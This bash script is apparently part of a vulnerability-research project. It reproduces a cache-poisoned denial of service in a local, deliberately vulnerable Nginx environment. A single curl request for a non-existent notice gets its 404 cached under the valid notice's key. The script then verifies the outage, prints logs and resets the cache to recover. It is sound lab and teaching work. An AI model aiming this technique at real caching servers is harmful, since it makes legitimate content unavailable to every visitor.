#!/usr/bin/env bash
# =============================================================================
# Scenario B - Cache-Poisoned Denial of Service (vulnerable environment, cURL)
# Work package 02 - Vulnerability Research (Ilvina Akhmetzianova)
#
# One request for a non-existent notice (/notice?id=999) returns 404. The
# vulnerable cache key ignores the query string and caches the error under the
# same key used by the valid notice (/notice?id=1).
# =============================================================================
set -euo pipefail

ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
cd "$ROOT_DIR"

BASE_URL="${BASE_URL:-http://127.0.0.1:8088}"
TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

step() { printf '\n=== %s ===\n' "$*"; }

header() {
  local name="$1" file="$2"
  { grep -iE "^${name}:" "$file" | tr -d '\r' | tail -n 1 | sed 's/^[^:]*:[[:space:]]*//'; } || true
}

status_line() { head -n 1 "$1" | tr -d '\r'; }

page_heading() {
  { grep -o '<h1>[^<]*' "$1" | head -n 1 | sed 's/<h1>//'; } || true
}

notice_error() {
  { grep -o 'Notice #[0-9]* does not exist on the notice board.' "$1" | head -n 1; } || true
}

show_response() {
  local label="$1" headers="$2" body="$3"
  echo "Client          : $label"
  echo "HTTP status     : $(status_line "$headers")"
  echo "X-Cache-Status  : $(header X-Cache-Status "$headers")"
  echo "Cache-Control   : $(header Cache-Control "$headers")"
  echo "X-Rendered-At   : $(header X-Rendered-At "$headers")"
  echo "Page heading    : $(page_heading "$body")"
  local err
  err="$(notice_error "$body")"
  if [[ -n "$err" ]]; then
    echo "Error message   : $err"
  fi
}

HEALTH="$(curl -fsS "$BASE_URL/healthz")"
if ! grep -q '"mode":"vulnerable"' <<<"$HEALTH"; then
  echo "This demonstration reproduces the vulnerability and requires the VULNERABLE environment." >&2
  echo "Current /healthz: $HEALTH" >&2
  echo "Run ./scripts/deploy.sh vulnerable and try again." >&2
  exit 2
fi

echo "Scenario B: Cache-Poisoned Denial of Service"
echo "Target        : $BASE_URL/notice?id=1 (valid notice)"
echo "Poison request: $BASE_URL/notice?id=999 (non-existent notice)"

step "0. Clear the Nginx cache"
./scripts/reset-cache.sh

step "1. Normal visitor #1 requests the valid notice (cold cache)"
curl -sS -D "$TMP_DIR/v1.h" -o "$TMP_DIR/v1.b" -A "normal-visitor-1" "$BASE_URL/notice?id=1"
show_response "normal-visitor-1" "$TMP_DIR/v1.h" "$TMP_DIR/v1.b"

step "2. Normal visitor #2 requests the same notice (warm cache)"
curl -sS -D "$TMP_DIR/v2.h" -o "$TMP_DIR/v2.b" -A "normal-visitor-2" "$BASE_URL/notice?id=1"
show_response "normal-visitor-2" "$TMP_DIR/v2.h" "$TMP_DIR/v2.b"

if [[ "$(header X-Cache-Status "$TMP_DIR/v2.h")" != "HIT" ]]; then
  echo "ERROR: the warm-cache request did not return a cache HIT." >&2
  exit 1
fi

step "3. Clear the cache before the attack"
./scripts/reset-cache.sh

step "4. Attacker sends ONE request for a non-existent notice (?id=999)"
curl -sS -D "$TMP_DIR/att.h" -o "$TMP_DIR/att.b" -A "attacker-client" "$BASE_URL/notice?id=999"
show_response "attacker-client" "$TMP_DIR/att.h" "$TMP_DIR/att.b"

step "5. Independent visitor requests the VALID notice (?id=1)"
curl -sS -D "$TMP_DIR/vic.h" -o "$TMP_DIR/vic.b" -A "independent-visitor" "$BASE_URL/notice?id=1"
show_response "independent-visitor" "$TMP_DIR/vic.h" "$TMP_DIR/vic.b"

step "6. Another visitor one second later (error persistence)"
sleep 1
curl -sS -D "$TMP_DIR/vic2.h" -o "$TMP_DIR/vic2.b" -A "visitor-one-second-later" "$BASE_URL/notice?id=1"
show_response "visitor-one-second-later" "$TMP_DIR/vic2.h" "$TMP_DIR/vic2.b"

step "7. Result"
VICTIM_STATUS="$(head -n 1 "$TMP_DIR/vic.h" | tr -d '\r' | awk '{print $2}')"
VICTIM_CACHE="$(header X-Cache-Status "$TMP_DIR/vic.h")"
VICTIM_ERROR="$(notice_error "$TMP_DIR/vic.b")"
if [[ "$VICTIM_STATUS" == "404" && "$VICTIM_CACHE" == "HIT" && "$VICTIM_ERROR" == "Notice #999 does not exist on the notice board." ]]; then
  echo "DENIAL OF SERVICE: the valid notice is unavailable; a cached error is served to every visitor."
  echo "Valid notice requested         : $BASE_URL/notice?id=1"
  echo "Status served to the visitor   : HTTP $VICTIM_STATUS (cache $VICTIM_CACHE)"
  echo "Cached error message           : $VICTIM_ERROR"
  echo "Attacker render time           : $(header X-Rendered-At "$TMP_DIR/att.h")"
  echo "First visitor render time      : $(header X-Rendered-At "$TMP_DIR/vic.h")"
  echo "Second visitor render time     : $(header X-Rendered-At "$TMP_DIR/vic2.h")"
  echo "Traffic needed                 : one request (no high-volume traffic)"
else
  echo "ERROR: expected a cached 404 for the valid notice, got status=$VICTIM_STATUS cache=$VICTIM_CACHE" >&2
  exit 1
fi

step "8. Nginx access log (real entries)"
docker compose logs --no-log-prefix --tail=60 nginx 2>&1 | grep -E '"GET /notice' | tail -n 7 || true

step "9. Recovery: controlled cache reset"
./scripts/reset-cache.sh
curl -sS -D "$TMP_DIR/rec.h" -o "$TMP_DIR/rec.b" -A "visitor-after-reset" "$BASE_URL/notice?id=1"
show_response "visitor-after-reset" "$TMP_DIR/rec.h" "$TMP_DIR/rec.b"

RECOVERED_STATUS="$(head -n 1 "$TMP_DIR/rec.h" | tr -d '\r' | awk '{print $2}')"
if [[ "$RECOVERED_STATUS" == "200" ]]; then
  echo "RECOVERED: after the cache reset the legitimate notice is available again."
else
  echo "ERROR: the legitimate notice did not recover after the cache reset." >&2
  exit 1
fi

echo
echo "Note: without a manual reset, the cached error disappears when the cache TTL"
echo "expires. Run ./scripts/run-expiry-test.sh to verify expiry automatically."
